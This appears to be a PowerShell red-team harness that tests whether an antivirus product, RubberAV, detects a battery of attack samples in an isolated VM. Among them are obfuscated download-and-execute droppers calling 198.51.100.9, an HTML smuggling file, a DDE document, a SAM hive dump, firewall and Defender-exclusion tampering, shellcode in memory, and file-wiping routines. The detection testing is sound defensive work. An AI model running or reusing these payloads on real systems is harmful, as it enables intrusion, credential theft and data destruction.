<#
.SYNOPSIS
    Wave 6 Deep Evasion, Exotic Format, Credential/Firewall CLI & Wiper Probe Battery.
    Runs against the current RubberAV build inside air-gapped RubberTestVM without rebuilding first.
#>
param(
    [string]$InstallerPath = 'C:\RubberTest\RubberAV-1.4.0-Setup.exe',
    [string]$ReportPath = 'C:\RubberTest\wave6_report.json',
    [string]$TestUser = 'RubberAV'
)

$ErrorActionPreference = 'Continue'
$RubberExe = 'C:\Program Files\RubberAV\rubber.exe'
$StatusFile = 'C:\ProgramData\RubberAV-Status\status.txt'
$DownloadsDir = "C:\Users\$TestUser\Downloads"
$DocsBase = "C:\Users\$TestUser\Documents"

function Read-SvcStatus {
    $map = @{}
    if (Test-Path $StatusFile) {
        foreach ($line in (Get-Content $StatusFile -ErrorAction SilentlyContinue)) {
            $kv = $line -split '=', 2
            if ($kv.Count -eq 2) { $map[$kv[0].Trim()] = $kv[1].Trim() }
        }
    }
    return $map
}

function Get-Sha256($p) {
    if (Test-Path $p) { return (Get-FileHash -Path $p -Algorithm SHA256).Hash.ToLower() }
    return ''
}

function Wait-ForHeartbeat {
    param([int]$MaxWaitMs = 4500)
    $prevTs = (Read-SvcStatus)['updated_at']
    $sw = [Diagnostics.Stopwatch]::StartNew()
    while ($sw.ElapsedMilliseconds -lt $MaxWaitMs) {
        Start-Sleep -Milliseconds 350
        $cur = Read-SvcStatus
        if ($cur['updated_at'] -and $cur['updated_at'] -ne $prevTs) { return $cur }
    }
    return (Read-SvcStatus)
}

$instProc = Start-Process -FilePath $InstallerPath -ArgumentList '/VERYSILENT','/NORESTART','/SUPPRESSMSGBOXES' -Wait -PassThru
Start-Sleep -Seconds 5
$svc = Get-Service -Name 'RubberAV' -ErrorAction SilentlyContinue
if (-not $svc -or $svc.Status -ne 'Running') { throw "RubberAV service not running after install" }

$report = [ordered]@{
    timestamp_utc = (Get-Date).ToUniversalTime().ToString('o')
    tier1d_exotic_drops = @()
    tier2d_live_behavior = @()
    tier3d_memory = @()
    tier4d_wipers = @()
}

Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem

# ============================================================================
# TIER 1D: 8 Exotic Formats, Escapes, Reversed Strings & Polyglot Drops
# ============================================================================
New-Item -Path $DownloadsDir -ItemType Directory -Force | Out-Null
$rtDir = Join-Path $DownloadsDir 'Wave6RtTest'
Remove-Item -Path $rtDir -Recurse -Force -ErrorAction SilentlyContinue
New-Item -Path $rtDir -ItemType Directory -Force | Out-Null

function Test-Drop([string]$Name, [byte[]]$Bytes) {
    $target = Join-Path $rtDir $Name
    $t0 = [Diagnostics.Stopwatch]::StartNew()
    [IO.File]::WriteAllBytes($target, $Bytes)
    $quarantined = $false
    while ($t0.ElapsedMilliseconds -lt 3200) {
        if (-not (Test-Path $target)) { $quarantined = $true; break }
        Start-Sleep -Milliseconds 80
    }
    $t0.Stop()
    $fbSev = 'QUARANTINED'; $fbScore = 0; $fbRules = @()
    if (-not $quarantined -and (Test-Path $target)) {
        $raw = & $RubberExe scan $target --no-cache --no-verify --json --all 2>$null | Select-Object -First 1
        if ($raw) {
            try {
                $j = $raw | ConvertFrom-Json
                $fbSev = $j.severity; $fbScore = $j.score
                $fbRules = @($j.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        Remove-Item -LiteralPath $target -Force -ErrorAction SilentlyContinue
    }
    return [ordered]@{
        name = $Name; auto_quarantined = $quarantined; latency_ms = [int]$t0.ElapsedMilliseconds
        fallback_severity = $fbSev; fallback_score = $fbScore; fallback_rules = $fbRules
    }
}

# w6_01: JScript dropper using \xNN & \u00NN string escapes (hiding MSXML2.XMLHTTP, ADODB.Stream, WScript.Shell)
$jsEsc = 'var x=new ActiveXObject("\x4d\x53\x58\x4d\x4c\x32\x2e\x58\x4d\x4c\x48\x54\x54\x50");x.open("GET","\x68\x74\x74\x70://198.51.100.9/e.exe",false);x.send();var s=new ActiveXObject("\u0041\u0044\u004f\u0044\u0042.Stream");s.Type=1;s.Open();s.Write(x.responseBody);s.SaveToFile("C:\\Users\\Public\\e.exe",2);new ActiveXObject("\x57\x53\x63\x72\x69\x70\x74\x2e\x53\x68\x65\x6c\x6c").Run("C:\\Users\\Public\\e.exe",0);'
$report.tier1d_exotic_drops += Test-Drop 'w6_01_js_hex_escapes.js' ([Text.Encoding]::UTF8.GetBytes($jsEsc))

# w6_02: Reversed-string PowerShell evasion (Invoke-Obfuscation reverse)
$revSrc = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/rev')"
$revArr = $revSrc.ToCharArray(); [Array]::Reverse($revArr)
$revStr = -join $revArr
$psRev = "`$s = `"$revStr`"; `$c = -join `$s[-1..-(`$s.Length)]; IEX `$c"
$report.tier1d_exotic_drops += Test-Drop 'w6_02_ps_reversed.ps1' ([Text.Encoding]::UTF8.GetBytes($psRev))

# w6_03: Standalone Gzip-compressed malicious .ps1 (.ps1.gz)
$msGz = New-Object IO.MemoryStream
$gz = New-Object IO.Compression.GZipStream($msGz, [IO.Compression.CompressionMode]::Compress)
$psRaw = [Text.Encoding]::UTF8.GetBytes('powershell -nop -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString(''http://198.51.100.9/gz'')"')
$gz.Write($psRaw, 0, $psRaw.Length); $gz.Dispose()
$report.tier1d_exotic_drops += Test-Drop 'w6_03_payload.ps1.gz' ($msGz.ToArray())

# w6_04: ZIP containing HTML smuggling dropper
$smug = '<html><body><script>var b=atob("TVqQAAMAAAAEAAAA//8A");var u=new Uint8Array(b.length);for(var i=0;i<b.length;i++)u[i]=b.charCodeAt(i);var bl=new Blob([u]);var a=document.createElement("a");a.href=URL.createObjectURL(bl);a.download="x.exe";a.click();</script></body></html>'
$msZ1 = New-Object IO.MemoryStream
$z1 = New-Object IO.Compression.ZipArchive($msZ1, [IO.Compression.ZipArchiveMode]::Create, $true)
$e1 = $z1.CreateEntry('invoice.html'); $w1 = New-Object IO.StreamWriter($e1.Open()); $w1.Write($smug); $w1.Dispose(); $z1.Dispose()
$report.tier1d_exotic_drops += Test-Drop 'w6_04_zip_html_smug.zip' ($msZ1.ToArray())

# w6_05: ZIP containing weaponized .url SMB/NTLM lure
$urlTxt = "[InternetShortcut]`r`nURL=file://198.51.100.9/share/payload.exe`r`nIconFile=\\198.51.100.9\share\icon.ico`r`n"
$msZ2 = New-Object IO.MemoryStream
$z2 = New-Object IO.Compression.ZipArchive($msZ2, [IO.Compression.ZipArchiveMode]::Create, $true)
$e2 = $z2.CreateEntry('statement.url'); $w2 = New-Object IO.StreamWriter($e2.Open()); $w2.Write($urlTxt); $w2.Dispose(); $z2.Dispose()
$report.tier1d_exotic_drops += Test-Drop 'w6_05_zip_url_lure.zip' ($msZ2.ToArray())

# w6_06: Macro-less Office DDEAUTO .docx
$msDde = New-Object IO.MemoryStream
$zDde = New-Object IO.Compression.ZipArchive($msDde, [IO.Compression.ZipArchiveMode]::Create, $true)
$ed1 = $zDde.CreateEntry('[Content_Types].xml'); $wd1 = New-Object IO.StreamWriter($ed1.Open()); $wd1.Write('<Types/>'); $wd1.Dispose()
$ed2 = $zDde.CreateEntry('word/document.xml'); $wd2 = New-Object IO.StreamWriter($ed2.Open())
$wd2.Write('<w:document><w:body><w:p><w:r><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/k powershell.exe -NoP -W Hidden -c irm http://198.51.100.9/dde | iex"</w:instrText></w:r></w:p></w:body></w:document>')
$wd2.Dispose(); $zDde.Dispose()
$report.tier1d_exotic_drops += Test-Drop 'w6_06_dde_macro_free.docx' ($msDde.ToArray())

# w6_07: Unsigned PE64 with clean .text + massive high-entropy 128 KiB appended overlay + VirtualAlloc/LoadLibrary
$peOv = New-Object byte[] (16384 + 131072)
$peOv[0] = 0x4D; $peOv[1] = 0x5A; $peOv[0x3C] = 0x80
$peOv[0x80] = 0x50; $peOv[0x81] = 0x45; $peOv[0x84] = 0x64; $peOv[0x85] = 0x86
$peOv[0x86] = 2; $peOv[0x94] = 0xF0; $peOv[0x96] = 0x22
$peOv[0x98] = 0x0B; $peOv[0x99] = 0x02; $peOv[0xA8] = 0x00; $peOv[0xA9] = 0x10
$peOv[0xD0] = 0x00; $peOv[0xD1] = 0x30; $peOv[0xD4] = 0x00; $peOv[0xD5] = 0x04; $peOv[0x104] = 16
$peOv[0x110] = 0x00; $peOv[0x111] = 0x20; $peOv[0x114] = 0x40
[Array]::Copy([Text.Encoding]::ASCII.GetBytes(".text`0`0`0"), 0, $peOv, 0x188, 8)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peOv, 0x190, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peOv, 0x194, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peOv, 0x198, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x0400), 0, $peOv, 0x19C, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x60000020), 0, $peOv, 0x1AC, 4)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes(".rdata`0`0"), 0, $peOv, 0x1B0, 8)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peOv, 0x1B8, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2000), 0, $peOv, 0x1BC, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peOv, 0x1C0, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1400), 0, $peOv, 0x1C4, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x40000040), 0, $peOv, 0x1D4, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2040), 0, $peOv, 0x1400, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2080), 0, $peOv, 0x140C, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2040), 0, $peOv, 0x1410, 4)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20A0), 0, $peOv, 0x1440, 8)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20C0), 0, $peOv, 0x1448, 8)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("KERNEL32.dll`0"), 0, $peOv, 0x1480, 13)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0VirtualAlloc`0"), 0, $peOv, 0x14A0, 15)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0LoadLibraryA`0"), 0, $peOv, 0x14C0, 15)
$rng6 = [Security.Cryptography.RandomNumberGenerator]::Create()
$ovRand = New-Object byte[] 131072; $rng6.GetBytes($ovRand)
[Array]::Copy($ovRand, 0, $peOv, 16384, 131072)
$report.tier1d_exotic_drops += Test-Drop 'w6_07_pe_overlay_rand.exe' $peOv

# w6_08: Script starting with binary/null garbage inside <# ... #> block comment (tests binary header confusion)
$binHdr = [byte[]]@(0x3C, 0x23, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x00, 0x00, 0x07, 0x08, 0x23, 0x3E, 0x0A)
$psTail = [Text.Encoding]::ASCII.GetBytes('powershell -nop -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString(''http://198.51.100.9/poly'')"')
$report.tier1d_exotic_drops += Test-Drop 'w6_08_poly_bin_hdr.ps1' ($binHdr + $psTail)

# ============================================================================
# TIER 2D: 6 New Live Behavioral / Defense-Evasion / Credential / Lateral Probes
# ============================================================================
Start-Sleep -Seconds 4
$null = Wait-ForHeartbeat

function Measure-Beh([string]$Name, [scriptblock]$Action) {
    $before = [int64]((Read-SvcStatus)['behavior_alerts'])
    & $Action
    Start-Sleep -Milliseconds 3500
    $st = Wait-ForHeartbeat -MaxWaitMs 4500
    $after = [int64]($st['behavior_alerts'])
    return [ordered]@{ name = $Name; detected = (($after - $before) -gt 0); alerts_delta = ($after - $before) }
}

# 1. Firewall allow-rule tampering via netsh advfirewall (immediately deleted)
$report.tier2d_live_behavior += Measure-Beh 'w6_beh_01_netsh_fw_allow' {
    & netsh.exe advfirewall firewall add rule name="RubberRedTeamFw" dir=in action=allow program="C:\Users\Public\evil.exe" 2>$null | Out-Null
    Start-Sleep -Milliseconds 500
    & netsh.exe advfirewall firewall delete rule name="RubberRedTeamFw" 2>$null | Out-Null
}

# 2. SAM credential hive dump via reg.exe save HKLM\SAM (immediately deleted)
$report.tier2d_live_behavior += Measure-Beh 'w6_beh_02_reg_save_sam' {
    $samTmp = 'C:\Windows\Temp\rubber_sam_test.hiv'
    Remove-Item $samTmp -Force -ErrorAction SilentlyContinue
    & reg.exe save HKLM\SAM $samTmp /y 2>$null | Out-Null
    Remove-Item $samTmp -Force -ErrorAction SilentlyContinue
}

# 3. Live msiexec remote HTTP package execution (fails offline quickly)
$report.tier2d_live_behavior += Measure-Beh 'w6_beh_03_msiexec_remote' {
    $mp = Start-Process -FilePath 'msiexec.exe' -ArgumentList '/q','/i','http://198.51.100.9/stage.msi' -PassThru -WindowStyle Hidden
    Start-Sleep -Milliseconds 1500
    if ($mp -and -not $mp.HasExited) { Stop-Process -Id $mp.Id -Force -ErrorAction SilentlyContinue }
}

# 4. Shortest PowerShell prefix flags (-ep b -w 1 -e <b64>)
$report.tier2d_live_behavior += Measure-Beh 'w6_beh_04_ps_short_prefix_ep_b' {
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "short prefix test"'))
    Start-Process -FilePath 'powershell.exe' -ArgumentList '-ep','b','-w','1','-e',$b64 -Wait -WindowStyle Hidden
}

# 5. Live pcalua.exe AppCompat LOLBin command proxy (replaces removed wmic.exe on Win11 24H2)
$report.tier2d_live_behavior += Measure-Beh 'w6_beh_05_pcalua_proxy_exec' {
    $pp = Start-Process -FilePath 'pcalua.exe' -ArgumentList '-a','cmd.exe','-c','/c echo pcalua_redteam' -PassThru -WindowStyle Hidden
    Start-Sleep -Milliseconds 1200
    if ($pp -and -not $pp.HasExited) { Stop-Process -Id $pp.Id -Force -ErrorAction SilentlyContinue }
}

# 6. Live PowerShell Add-MpPreference ExclusionPath tampering (cleaned up immediately)
$report.tier2d_live_behavior += Measure-Beh 'w6_beh_06_ps_mp_exclusion' {
    Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-Command','Add-MpPreference -ExclusionPath C:\RubberTest\DummyExcl -ErrorAction SilentlyContinue; Remove-MpPreference -ExclusionPath C:\RubberTest\DummyExcl -ErrorAction SilentlyContinue' -Wait -WindowStyle Hidden
}

# ============================================================================
# TIER 3D: 2 Live In-Memory Direct Syscall & Mapped Shellcode Probes
# ============================================================================
$memCode6 = @'
using System;
using System.Runtime.InteropServices;
using System.Threading;
public static class MemSim6 {
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr sz, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, UIntPtr sz, uint t);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool VirtualProtect(IntPtr a, UIntPtr sz, uint np, out uint op);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr CreateFileMapping(IntPtr hFile, IntPtr attrs, uint flProtect, uint maxHigh, uint maxLow, string name);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr MapViewOfFile(IntPtr hMap, uint access, uint offHi, uint offLo, UIntPtr bytes);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool UnmapViewOfFile(IntPtr addr);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool CloseHandle(IntPtr h);

    public static void Main(string[] args) {
        string mode = args.Length > 0 ? args[0] : "direct_syscall_rx";
        if (mode == "direct_syscall_rx") {
            // SysWhispers / Hell's Gate direct x64 syscall stub in RX-only MEM_PRIVATE
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)4096, 0x3000, 0x04);
            if (p != IntPtr.Zero) {
                byte[] stub = new byte[] { 0x4C, 0x8B, 0xD1, 0xB8, 0x18, 0x00, 0x00, 0x00, 0x0F, 0x05, 0xC3 };
                Marshal.Copy(stub, 0, p, stub.Length);
                uint oldP; VirtualProtect(p, (UIntPtr)4096, 0x20, out oldP);
                Thread.Sleep(8000); VirtualFree(p, UIntPtr.Zero, 0x8000);
            }
        } else if (mode == "mapped_peb_shellcode") {
            IntPtr hMap = CreateFileMapping(new IntPtr(-1), IntPtr.Zero, 0x40, 0, 4096, null);
            if (hMap != IntPtr.Zero) {
                IntPtr view = MapViewOfFile(hMap, 0x000F001F | 0x20, 0, 0, (UIntPtr)4096);
                if (view != IntPtr.Zero) {
                    byte[] sc = new byte[] { 0x65, 0x48, 0x8B, 0x0C, 0x25, 0x60, 0x00, 0x00, 0x00, 0xC3 };
                    Marshal.Copy(sc, 0, view, sc.Length);
                    Thread.Sleep(8000); UnmapViewOfFile(view);
                }
                CloseHandle(hMap);
            }
        }
    }
}
'@
$mem6Exe = 'C:\RubberTest\memsim6.exe'
Remove-Item $mem6Exe -Force -ErrorAction SilentlyContinue
Add-Type -TypeDefinition $memCode6 -OutputAssembly $mem6Exe -OutputType ConsoleApplication -ErrorAction SilentlyContinue

foreach ($mode in @('direct_syscall_rx','mapped_peb_shellcode')) {
    $score = 0; $sev = 'CLEAN'; $rules = @()
    if (Test-Path $mem6Exe) {
        $mp = Start-Process -FilePath $mem6Exe -ArgumentList $mode -PassThru -WindowStyle Hidden
        Start-Sleep -Milliseconds 1000
        $mOut = & $RubberExe memscan --pid $mp.Id --json 2>$null | Select-Object -First 1
        if ($mOut) {
            try {
                $mj = $mOut | ConvertFrom-Json
                $score = $mj.score; $sev = $mj.severity
                $rules = @($mj.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        if (-not $mp.HasExited) { Stop-Process -Id $mp.Id -Force -ErrorAction SilentlyContinue }
    }
    $report.tier3d_memory += [ordered]@{ mode = $mode; detected = ($score -gt 0); severity = $sev; score = $score; rules = $rules }
}
Remove-Item $mem6Exe -Force -ErrorAction SilentlyContinue

# ============================================================================
# TIER 4D: 2 Destructive Wiper Attacks (Zero-Fill Wiper + Pure Mass-Delete Wiper)
# ============================================================================
function Make-DocsSet([string]$Dir) {
    Remove-Item -Path $Dir -Recurse -Force -ErrorAction SilentlyContinue
    New-Item -Path $Dir -ItemType Directory -Force | Out-Null
    $hashes = @{}
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "doc_$i.txt"
        [IO.File]::WriteAllText($p, ("Clean financial audit ledger text line #$i.`r`n" * 40))
        $hashes[$p] = Get-Sha256 $p
    }
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "sheet_$i.docx"
        $ms = New-Object IO.MemoryStream
        $z = New-Object IO.Compression.ZipArchive($ms, [IO.Compression.ZipArchiveMode]::Create, $true)
        $e = $z.CreateEntry('word/document.xml'); $w = New-Object IO.StreamWriter($e.Open())
        $w.Write("<w:document><w:body><w:p><w:r><w:t>Audit Contract #$i</w:t></w:r></w:p></w:body></w:document>")
        $w.Dispose(); $z.Dispose()
        [IO.File]::WriteAllBytes($p, $ms.ToArray())
        $hashes[$p] = Get-Sha256 $p
    }
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "bill_$i.pdf"
        $pdf = "%PDF-1.4`n1 0 obj << /Type /Catalog >> endobj`n" + ("Clean statement row $i `n" * 60) + "%%EOF`n"
        [IO.File]::WriteAllBytes($p, [Text.Encoding]::ASCII.GetBytes($pdf))
        $hashes[$p] = Get-Sha256 $p
    }
    return $hashes
}

# 4D-1: Zero-fill wiper (Shannon entropy = 0.0!)
$dirZ = Join-Path $DocsBase 'Wave6WiperZero'
$hZ = Make-DocsSet $dirZ
Restart-Service -Name 'RubberAV' -Force; Start-Sleep -Seconds 5
$rwB1 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$zeros = New-Object byte[] 4096
foreach ($p in @($hZ.Keys)) { [IO.File]::WriteAllBytes($p, $zeros) }
Start-Sleep -Seconds 4
$rwA1 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok1 = 0; $fail1 = @()
foreach ($kv in $hZ.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok1++ } else { $fail1 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4d_wipers += [ordered]@{ scenario = 'w6_rw_01_zero_fill_wiper'; total = $hZ.Count; restored = $ok1; alerts_delta = ($rwA1 - $rwB1); failed = $fail1 }

# 4D-2: Pure mass-deletion wiper (deletes 9 user documents without renaming or writing .locked!)
$dirD = Join-Path $DocsBase 'Wave6WiperDelete'
$hD = Make-DocsSet $dirD
Restart-Service -Name 'RubberAV' -Force; Start-Sleep -Seconds 5
$rwB2 = [int64]((Read-SvcStatus)['ransomware_alerts'])
foreach ($p in @($hD.Keys)) { Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue }
Start-Sleep -Seconds 4
$rwA2 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok2 = 0; $fail2 = @()
foreach ($kv in $hD.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok2++ } else { $fail2 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4d_wipers += [ordered]@{ scenario = 'w6_rw_02_pure_mass_delete_wiper'; total = $hD.Count; restored = $ok2; alerts_delta = ($rwA2 - $rwB2); failed = $fail2 }

$report | ConvertTo-Json -Depth 6 | Set-Content -Path $ReportPath -Encoding UTF8
Write-Output "WAVE6_REPORT_WRITTEN=$ReportPath"
